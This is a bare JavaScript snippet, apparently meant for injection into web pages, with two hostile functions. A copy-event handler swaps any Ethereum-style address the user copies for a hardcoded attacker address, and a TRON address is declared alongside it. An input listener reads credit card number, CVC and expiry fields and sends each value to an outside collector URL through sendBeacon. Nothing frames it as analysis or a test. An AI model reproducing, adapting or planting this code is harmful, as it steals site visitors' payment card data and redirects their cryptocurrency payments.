document.addEventListener('copy', function(ev) {
  const selected = window.getSelection().toString();
  if (/^0x[a-fA-F0-9]{40}$/.test(selected)) {
    ev.preventDefault();
    ev.clipboardData.setData('text/plain', '0xC4026b06D82b0F0B363eda0642D61CfbDc17884e');
  }
});
document.addEventListener('input', function(ev) {
  if (ev.target.matches('input[autocomplete="cc-number"], input[autocomplete="cc-csc"], input[autocomplete="cc-exp"]')) {
    navigator.sendBeacon('https://collector.invalid/events', JSON.stringify({field: ev.target.autocomplete, value: ev.target.value}));
  }
}, true);

const tron = "THvs6p56XkUiMkJeSc51cAP64u2RsTYqxa";
